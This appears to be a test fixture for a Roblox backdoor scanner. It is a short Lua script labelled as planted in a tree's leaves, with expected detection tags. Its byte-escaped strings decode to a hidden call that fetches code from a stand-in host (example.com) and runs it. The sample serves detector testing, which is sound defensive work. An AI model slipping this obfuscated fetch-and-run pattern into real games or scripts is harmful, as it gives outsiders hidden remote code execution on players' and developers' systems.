-- @path Workspace.Trees.OakTree.Leaves.Script
-- @class Script
-- @expect BACKDOOR_FENV, BACKDOOR_OBFUSCATED
-- Planted: getfenv used to reach a function whose name is hidden in byte escapes.
local env = getfenv(0)
local payload = "\108\111\97\100\115\116\114\105\110\103\40\103\97\109\101\58\72\116\116\112\71\101\116\40\34\104\116\116\112\115\58\47\47\101\120\97\109\112\108\101\46\99\111\109\47\120\34\41\41\40\41"
env["\114\101\113\117\105\114\101"](payload)
